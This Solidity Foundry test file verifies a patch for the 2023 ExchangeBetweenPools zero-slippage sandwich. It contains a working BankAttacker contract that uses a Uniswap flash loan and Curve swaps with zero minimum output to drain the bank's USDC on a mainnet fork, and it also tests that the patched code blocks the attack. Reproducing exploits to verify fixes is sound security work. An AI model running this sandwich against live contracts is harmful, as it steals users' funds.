// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the ExchangeBetweenPools zero-slippage sandwich (May 2023).
//
// The fix (patch/fix.diff): doExchange() passes min_dy = camount * 99 / 100 to
// Curve's exchange_underlying instead of 0. USDC and USDT both have 6 decimals and
// this contract only sells USDC for USDT, so a fill worse than 1% from par reverts
// inside the yPool. The patched runtime in patch/runtime/<address>.hex is the patched
// source compiled with the on-chain contract's compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the code the Playground runs
// in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-05-ERC20TokenBank_exp -vv

interface IERC20Mini {
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
    function decimals() external view returns (uint8);
}

interface IExchangeBetweenPools {
    function doExchange(uint256 amounts) external returns (bool);
}

interface ICurveYSwap {
    function exchange_underlying(int128 i, int128 j, uint256 dx, uint256 min_dy) external;
}

interface IUniPairV3 {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

IERC20Mini constant USDC = IERC20Mini(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
IERC20Mini constant USDT = IERC20Mini(0xdAC17F958D2ee523a2206206994597C13D831ec7);
IExchangeBetweenPools constant EXCHANGE = IExchangeBetweenPools(0x765b8d7Cd8FF304f796f4B6fb1BCf78698333f6D);
ICurveYSwap constant CURVE = ICurveYSwap(0x45F783CCE6B7FF23B2ab2D70e416cdb7D6055f51);
IUniPairV3 constant PAIR = IUniPairV3(0x5777d92f208679DB4b9778590Fa3CAB3aC9e2168);
address constant FROM_BANK = 0x9Ab872A34139015Da07EE905529a8842a6142971;
address constant TO_BANK = 0x21A3dbeE594a3419D6037D6D8Cee0B1E10Bf345C;

/// The DeFiHackLabs attack from test/ERC20TokenBank_exp.sol, moved into its own
/// contract so it can run against both versions.
contract BankAttacker {
    uint256 constant victimAmount = 119_023_523_157;

    function run() external {
        USDC.approve(address(CURVE), type(uint256).max);
        address(USDT).call(abi.encodeWithSignature("approve(address,uint256)", address(CURVE), type(uint256).max));
        PAIR.flash(address(this), 0, 120_000 * 1e6, new bytes(1));
    }

    function uniswapV3FlashCallback(uint256, uint256 amount1, bytes calldata) external {
        CURVE.exchange_underlying(1, 2, 120_000 * 1e6, 0);
        EXCHANGE.doExchange(victimAmount);
        CURVE.exchange_underlying(2, 1, USDT.balanceOf(address(this)), 0);
        USDC.transfer(address(PAIR), 120_000 * 1e6 + amount1);
    }
}

contract ERC20TokenBankPatchTest is Test {
    uint256 constant VICTIM_AMOUNT = 119_023_523_157;
    uint256 constant HONEST_AMOUNT = 10_000 * 1e6;
    string constant PATCHED_RUNTIME = "patch/runtime/0x765b8d7cd8ff304f796f4b6fb1bcf78698333f6d.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 17_376_906);
        vm.label(address(USDC), "USDC");
        vm.label(address(USDT), "USDT");
        vm.label(address(EXCHANGE), "ExchangeBetweenPools");
        vm.label(address(CURVE), "curveYSwap");
        vm.label(FROM_BANK, "from_bank");
        vm.label(TO_BANK, "to_bank");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(EXCHANGE), code);
    }

    /// Control: the unpatched contract sells the bank's USDC into the skewed pool.
    function test_vulnerable_drainsBank() public {
        uint256 bankBefore = USDC.balanceOf(FROM_BANK);
        BankAttacker attacker = new BankAttacker();
        attacker.run();

        uint256 profit = USDC.balanceOf(address(attacker));
        uint256 bankAfter = USDC.balanceOf(FROM_BANK);
        emit log_named_decimal_uint("vulnerable: attacker USDC", profit, 6);
        emit log_named_decimal_uint("vulnerable: bank USDC left", bankAfter, 6);
        assertEq(bankAfter, bankBefore - VICTIM_AMOUNT, "bank should be emptied of the sold USDC");
        assertEq(profit, 111_500_390_369, "unpatched sandwich profit");
    }

    /// The same attack against the patched runtime reverts, and the bank keeps its USDC.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 bankBefore = USDC.balanceOf(FROM_BANK);
        uint256 toBefore = USDT.balanceOf(TO_BANK);
        BankAttacker attacker = new BankAttacker();

        vm.expectRevert(bytes("Exchange resulted in fewer coins than expected"));
        attacker.run();

        assertEq(USDC.balanceOf(FROM_BANK), bankBefore, "bank USDC unchanged");
        assertEq(USDT.balanceOf(TO_BANK), toBefore, "to_bank received no USDT");
        assertEq(USDC.balanceOf(address(attacker)), 0, "attacker keeps nothing");
        assertEq(USDC.balanceOf(address(EXCHANGE)), 0, "exchange holds no USDC");
    }

    /// An unskewed rebalance still swaps USDC for USDT inside the 1% band.
    function test_patched_honestExchangeSucceeds() public {
        _applyPatch();
        uint256 bankBefore = USDC.balanceOf(FROM_BANK);
        uint256 toBefore = USDT.balanceOf(TO_BANK);

        bool ok = EXCHANGE.doExchange(HONEST_AMOUNT);
        assertTrue(ok, "doExchange returns true");

        uint256 spent = bankBefore - USDC.balanceOf(FROM_BANK);
        uint256 got = USDT.balanceOf(TO_BANK) - toBefore;
        emit log_named_decimal_uint("honest: USDC sold", spent, 6);
        emit log_named_decimal_uint("honest: USDT received", got, 6);

        assertEq(spent, HONEST_AMOUNT, "bank pays the requested USDC");
        assertGe(got, HONEST_AMOUNT * 99 / 100, "at least 99% of par");
        assertLt(got, HONEST_AMOUNT, "the pool fee means less than 1:1");
        assertEq(USDC.balanceOf(address(EXCHANGE)), 0, "no USDC left on the exchange");
        assertEq(USDT.balanceOf(address(EXCHANGE)), 0, "USDT was forwarded to to_bank");
    }
}
